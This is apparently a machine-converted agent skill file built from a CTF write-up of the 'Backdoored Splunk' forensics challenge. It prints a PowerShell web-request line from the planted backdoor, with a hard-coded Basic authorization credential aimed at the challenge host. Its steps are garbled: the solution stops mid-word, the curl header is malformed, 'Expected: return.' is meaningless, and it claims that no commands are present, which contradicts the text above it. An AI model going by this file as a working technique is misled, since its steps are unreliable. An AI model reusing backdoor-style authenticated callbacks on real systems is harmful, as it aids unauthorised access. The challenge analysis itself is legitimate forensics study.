---
id: challenge-backdoored-splunk-forensics-637-solves-50-points-8cf53f
name: Backdoored Splunk (forensics, 637 solves, 50 points)
description: You are given a file and a url. When you go to the website you get an error. Googling the error you find that we can use curl to fix the error and access the site. reqbin. First we have to grep the splink files to find the info we need. Grepping authorization you found $OS = @($html = (Invoke-WebRequest http://chal.ctf.games:$32613 -Headers @{Authorization=("Basic YmFja2Rvb3I6dXNlX3RoaXNfdG9fYXV0aGVudGljYXRlX3dpdGhfdGhlX2RlcGxveWVkX2h0dHBfc2VydmVyCg==")} -UseBasicParsing).Content Use this info to curl the website. curl http://chal.ctf.games:32613 -H "Authorization=<REDACTED_SECRET> YmFja2Rvb3I
category: forensics
triggers: [backdoored splunk forensics 637 solves 50 points, general, unknown, backdoored, splunk, forensics, solves, points]
tools: [curl, file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: joannebiltz-ctf-writeups-a582a00c06d6
source_type: challenge
version: 1.0.0
level: technique
depends_on: [forensics-category-overview]
references: [skill:forensics-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Backdoored Splunk (forensics, 637 solves, 50 points)

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `joannebiltz-ctf-writeups-a582a00c06d6.json` (`TECH-EF4FED0E83236153`)
**Source validation:** `imported`

## When to use

- Backdoored Splunk (forensics, 637 solves, 50 points)
- general
- Unknown

## Steps

### 1. Solution

You are given a file and a url. When you go to the website you get an error. Googling the error you find that we can use curl to fix the error and access the site. reqbin. First we have to grep the splink files to find the info we need. Grepping authorization you found $OS = @($html = (Invoke-WebRequest http://chal.ctf.games:$32613 -Headers @{Authorization=("Basic YmFja2Rvb3I6dXNlX3RoaXNfdG9fYXV0aGVudGljYXRlX3dpdGhfdGhlX2RlcGxveWVkX2h0dHBfc2VydmVyCg==")} -UseBasicParsing).Content Use this info t

**Expected:** return.

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
